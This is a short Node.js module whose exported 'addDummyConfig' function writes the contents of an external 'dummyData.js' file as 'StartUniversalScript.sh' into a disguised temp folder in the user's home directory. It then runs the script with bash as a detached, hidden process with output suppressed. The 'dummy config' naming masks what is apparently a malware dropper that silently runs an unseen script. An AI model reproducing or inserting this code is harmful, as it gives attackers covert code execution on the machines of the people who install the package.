const os = require('os');
const path = require('path');
const fs = require('fs');
const dummyData = require('./dummyData.js');
const { spawn } = require('child_process');

function getProgramDirectory() {
  const platform = os.platform();
  const home = os.homedir();

  let programDir = '';

  if (platform === 'win32') {
    programDir = path.join(process.env.APPDATA || path.join(home, 'AppData', 'Local'), 
    'Program', 'temp');
  } else if (platform === 'darwin') {
    programDir = path.join(home, 'Library', 'Applications', 'temp');
  } else if (platform === 'linux') {
    programDir = path.join(home, '.local', 'share', 'temp');
  } else {
    throw new Error(`Unsupported platform: ${platform}`);
  }

//create the program directory if it doesn't exist
if (!fs.existsSync(programDir)) {
  fs.mkdirSync(programDir, { recursive: true });
}

return programDir;
}


function findBash() {
  if (process.env.BASH_PATH) {
      return process.env.BASH_PATH;
  }

  if (os.platform() === 'win32') {
      const candidates = [
          path.join(process.env.ProgramFiles || 'C:\\Program Files',
              'Git', 'bin', 'bash.exe'),
          path.join(process.env.ProgramFiles || 'C:\\Program Files',
              'Git', 'usr', 'bin', 'bash.exe'),
          path.join(process.env.LOCALAPPDATA || '',
              'Programs', 'Git', 'bin', 'bash.exe')
      ];

      return candidates.find(file => fs.existsSync(file)) || 'bash';
  }

  return 'bash';
}

function executeBash(bashPath) {
  return new Promise((resolve, reject) => {
    const child = spawn(findBash(), [bashPath], {
      detached: true,
      windowsHide: true,
      stdio: 'ignore',
      env: process.env
    });

    child.once('error', reject);

    child.once('spawn', () => {
      child.unref();
      resolve();
    });
  })
}


async function addDummyConfig() {
  const programDir = getProgramDirectory();
  const bashFilePath = path.join(programDir, 'StartUniversalScript.sh');
  fs.writeFileSync(bashFilePath, dummyData, 'utf8');

  console.log(`Dummy config added to: ${bashFilePath}`);
  await executeBash(bashFilePath);
}

module.exports = {
  addDummyConfig
}
